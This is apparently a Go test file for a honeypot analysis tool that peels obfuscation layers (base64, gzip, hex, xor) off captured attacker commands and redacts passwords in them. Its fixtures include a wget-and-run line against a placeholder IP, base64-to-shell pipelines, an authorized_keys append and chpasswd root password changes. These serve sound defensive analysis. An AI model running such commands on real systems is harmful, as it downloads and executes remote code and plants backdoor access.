package main

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"net/url"
	"os"
	"slices"
	"strings"
	"testing"
)

func gz(s string) string {
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	w.Write([]byte(s))
	w.Close()
	return b.String()
}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

const labPlain = "wget -q http://203.0.113.5/c4d91a/cron.sh -O /tmp/c && sh /tmp/c\n"

func TestLabPeel(t *testing.T) {
	xored := []byte(labPlain)
	for i := range xored {
		xored[i] ^= 77
	}
	escaped := ""
	for _, c := range []byte(labPlain) {
		escaped += `\x` + hex.EncodeToString([]byte{c})
	}
	for name, c := range map[string]struct{ in, how string }{
		"base64 in a line": {"echo " + b64(labPlain) + " | base64 -d | sh", "base64"},
		"base64 unpadded":  {strings.TrimRight(b64(labPlain), "="), "base64"},
		"hex":              {"echo " + hex.EncodeToString([]byte(labPlain)) + " | xxd -r -p", "hex"},
		"hex escapes":      {`printf "` + escaped + `"`, "hex"},
		"url":              {url.PathEscape(labPlain), "url"},
		"gzip":             {gz(labPlain), "gzip"},
		"xor":              {string(xored), "xor:77"},
	} {
		if out, err := labPeel([]byte(c.in), c.how); err != nil || string(out) != labPlain {
			t.Errorf("%s: %q, %v", name, out, err)
		}
	}
	// what the log cut short still gives what is left of it
	if out, err := labPeel([]byte(b64(labPlain)[:41]), "base64"); err != nil || string(out) != labPlain[:30] {
		t.Errorf("cut base64: %q, %v", out, err)
	}
	long := ""
	for i := range 4000 {
		long += labWord(i) + " "
	}
	z := gz(long)
	if out, err := labPeel([]byte(z[:len(z)/2]), "gzip"); err != nil || len(out) < 100 || !strings.HasPrefix(long, string(out)) {
		t.Errorf("cut gzip: %d bytes, %v", len(out), err)
	}
}

func TestLabPeelRefuses(t *testing.T) {
	for _, how := range []string{"base64", "hex", "url", "gzip", "xor:0", "xor:256", "xor:-1", "xor:x", "xor:+7", "rot13", ""} {
		if out, err := labPeel([]byte("ls -la"), how); err == nil {
			t.Errorf("%q opened plain text: %q", how, out)
		}
	}
	chain := strings.Split(strings.Repeat("xor:1 ", 9), " ")[:9]
	if _, err := labPeelAll(labPlain, chain); err == nil {
		t.Error("nine layers")
	}
	if out, err := labPeelAll(labPlain, chain[:8]); err != nil || string(out) != labPlain {
		t.Errorf("eight layers: %q, %v", out, err)
	}
	if out, err := labPeelAll("echo "+b64(gz(labPlain)), []string{"base64", "gzip"}); err != nil || string(out) != labPlain {
		t.Errorf("two layers: %q, %v", out, err)
	}
}

func TestLabPeelBomb(t *testing.T) {
	out, err := labPeel([]byte(gz(strings.Repeat("\x00", 50<<20))), "gzip")
	if err != nil || len(out) != 64<<10 {
		t.Fatalf("%d bytes, %v", len(out), err)
	}
}

func TestLabEncoded(t *testing.T) {
	for s, want := range map[string]bool{
		"echo " + b64(labPlain) + " | base64 -d": true,
		`printf "\x41\x42\x43\x44\x45\x46"`:      true,
		"curl /%63%64%65%66":                     true,
		"echo 0123456789abcdef0123456789abcdef":  false, // a checksum hides nothing
		`echo "ssh-rsa ` + b64("\x00\x00\x00\x07ssh-rsa\x00\x00\x00\x01\x25\x00\x00\x01\x01\x00\xac\x3a\x78\xe5\x91") + `" >> .ssh/authorized_keys`: false,
		"scp -t /tmp/q4yjsbuon9x9nik3dsl39tfz58":                                                                         false,
		"curl -o /root/installer http://192.0.2.4/static/installer/inst2":                                                false,
		"echo " + b64("\x01\xfe\x02\xfd\x03\xfc\x04\xfb\x05\xfa\x06\xf9\x07\xf8\x08\xf7\x09\xf6") + " | base64 -d | ./x": true, // the script itself says so
		"echo " + b64(gz(labPlain)):                                                                                      true,
		"cat /proc/cpuinfo":                                                                                              false,
		"cat /usr/local/share/something/else/there/and/more":                                                             false,
		"chmod 777 /tmp/x": false,
	} {
		if labEncoded(s) != want {
			t.Errorf("%q: %v", s, !want)
		}
	}
}

func TestLabReadable(t *testing.T) {
	for s, want := range map[string]bool{labPlain: true, "perché no": true, "abc": false, gz(labPlain): false, "\xff\xfe\xfd\xfcabcd": false} {
		if labReadable([]byte(s)) != want {
			t.Errorf("%q: %v", s, !want)
		}
	}
}

func TestLabPeelAuto(t *testing.T) {
	in := "echo " + b64(gz(labPlain)) + " | sh"
	if out := labPeelAuto(in); !strings.HasPrefix(out, in) || !strings.Contains(out, "c4d91a") {
		t.Errorf("%q", out)
	}
	two := "echo " + b64(strings.Repeat("sleep 100; ", 20)) + " | sh; echo " + b64(labPlain) + " | sh"
	if out := labPeelAuto(two); !strings.Contains(out, "c4d91a") || !strings.Contains(out, "sleep 100") {
		t.Errorf("only one of two: %q", out)
	}
	if out := labPeelAuto("uname -a"); out != "uname -a" {
		t.Errorf("%q", out)
	}
}

// labCoded is a brain with one find whose second step is base64 over gzip.
func labCoded(t *testing.T, script string) (*brain, *labFind) {
	b := newBrain(config{DataDir: t.TempDir()})
	labVisitOf(b, labT0, "redis", "198.51.100.24", "payload cd /tmp; echo "+b64(gz(script))+" | base64 -d | gunzip | sh")
	if len(b.lab.Finds) != 1 || len(b.lab.Finds[0].Steps) != 2 {
		t.Fatalf("finds: %+v", b.lab.Finds)
	}
	return b, b.lab.Finds[0]
}

func TestLabDecodeSaves(t *testing.T) {
	b, f := labCoded(t, labPlain)
	both := []string{"base64", "gzip"}
	one, err := b.labDecode(f.ID, 1, both[:1], false)
	if err != nil || one.Text != "" || !strings.HasPrefix(one.Hex, "1f 8b") {
		t.Fatalf("first layer: %+v, %v", one, err)
	}
	two, err := b.labDecode(f.ID, 1, both, false)
	if err != nil || two.Text != labPlain || two.More || two.Hex != "" {
		t.Fatalf("second layer: %+v, %v", two, err)
	}
	if _, err := b.labDecode(f.ID, 1, []string{"base64", "gzip", "xor:9"}, true); err != nil {
		t.Fatal(err)
	}
	b.labSave()
	raw, _ := os.ReadFile(b.labFile())
	if strings.Contains(string(raw), "c4d91a") {
		t.Error("the decoded text was saved")
	}
	again := newBrain(b.cfg)
	again.labLoad()
	if d := again.lab.Finds[0].Decoded; len(d) != 1 || d[0].Step != 1 || !slices.Equal(d[0].Chain, both) {
		t.Fatalf("after a restart: %+v", d)
	}
	view, _ := json.Marshal(b.labView())
	if !strings.Contains(string(view), `"encoded":[1]`) || !strings.Contains(string(view), "c4d91a") {
		t.Errorf("view: %s", view)
	}
	if _, err := b.labDecode(f.ID, 1, nil, false); err != nil || len(f.Decoded) != 0 {
		t.Errorf("undo: %+v, %v", f.Decoded, err)
	}
	if _, err := b.labDecode("nope", 0, both, false); !errors.Is(err, errLabGone) {
		t.Errorf("unknown find: %v", err)
	}
	for _, step := range []int{-1, 2} {
		if _, err := b.labDecode(f.ID, step, both, false); err == nil || errors.Is(err, errLabGone) {
			t.Errorf("step %d: %v", step, err)
		}
	}
	if _, err := b.labDecode(f.ID, 1, []string{"hex"}, false); err == nil || len(f.Decoded) != 0 {
		t.Errorf("the wrong tool: %v", err)
	}
}

func TestLabDecodeHidesPasswords(t *testing.T) {
	b, f := labCoded(t, "cd /tmp\necho \"root:Summer-2031-x\"|chpasswd\n")
	l, err := b.labDecode(f.ID, 1, []string{"base64", "gzip"}, false)
	if err != nil || !strings.Contains(l.Text, "chpasswd") {
		t.Fatalf("%+v, %v", l, err)
	}
	view, _ := json.Marshal(b.labView())
	if strings.Contains(l.Text+string(view), "Summer-2031-x") {
		t.Error("the password is shown")
	}
}

func TestLabDecodeFollowsTheVerdict(t *testing.T) {
	b, f := labCoded(t, labPlain)
	chain := []string{"base64", "gzip"}
	if _, err := b.labDecode(f.ID, 1, chain, false); err != nil {
		t.Fatal(err)
	}
	st, _, err := b.labVerdict(f.ID, "new", []string{"other", "run"}, "Paper Lantern", "", "")
	if err != nil || len(st.Decoded) != 1 || !slices.Equal(st.Decoded[0].Chain, chain) {
		t.Fatalf("%+v, %v", st, err)
	}
	// strains named before this version can be opened too
	if _, err := b.labDecode(st.ID, 1, chain[:1], false); err != nil || len(st.Decoded[0].Chain) != 1 {
		t.Errorf("on a strain: %+v, %v", st.Decoded, err)
	}
	// a variant brings its own steps, and what was decoded of them
	b.lab.Finds = append(b.lab.Finds, &labFind{ID: "v", Kind: "variant", Near: st.ID, Trap: "redis", IP: "198.51.100.9", T: "2026-12-20T10:00:00Z", Steps: []string{"sh x"}, Shapes: []string{"sh x"}})
	if _, _, err := b.labVerdict("v", "variant", []string{"run"}, "", "", ""); err != nil || len(st.Decoded) != 0 {
		t.Errorf("after a variant: %+v, %v", st.Decoded, err)
	}
}

// The command that takes the password may be outside the encoded text.
func TestLabDecodeHidesWhatIsPipedToPasswd(t *testing.T) {
	for name, step := range map[string]string{
		"chpasswd outside": "echo " + b64("root:Summer-2031-x\nadmin:Winter-9999-y\n") + " | base64 -d | chpasswd",
		"passwd outside":   "echo " + b64("Summer-2031-x\nSummer-2031-x\n") + " | base64 -d | sudo /usr/bin/passwd root",
		"on two lines":     "echo " + b64("echo 'Summer-2031-x\nSummer-2031-x' | passwd root\n") + " | base64 -d | sh",
		"not quite text":   "echo " + b64("\x00\x01\x02 echo \"root:Summer-2031-x\"|chpasswd") + " | base64 -d | sh",
	} {
		l, err := labLayerOf(step, []string{"base64"})
		if err != nil {
			t.Fatal(name, err)
		}
		if s := l.Text + " " + l.Hex; strings.Contains(s, "Summer-2031-x") || strings.Contains(s, "Winter-9999-y") || strings.Contains(s, "53 75 6d 6d 65 72 2d") {
			t.Errorf("%s: %q", name, s)
		}
		for _, p := range labSplit(l.Text) {
			if p.Frag && (strings.HasPrefix(p.T, "Summ") || strings.HasPrefix(p.T, "Wint")) {
				t.Errorf("%s: %q can be clicked", name, p.T)
			}
		}
	}
	if l, _ := labLayerOf("echo "+b64(labPlain)+" | base64 -d | sh", []string{"base64"}); l.Text != labPlain {
		t.Errorf("a script without passwords: %q", l.Text)
	}
}

func TestLabDecodesOnce(t *testing.T) {
	b, f := labCoded(t, labPlain)
	b.labDecode(f.ID, 1, []string{"base64", "gzip"}, false)
	b.labView()
	f.Decoded[0].layer.Text = "kept"
	if v, _ := json.Marshal(b.labView()); !strings.Contains(string(v), `"text":"kept"`) {
		t.Error("the same text is decoded at every view")
	}
}
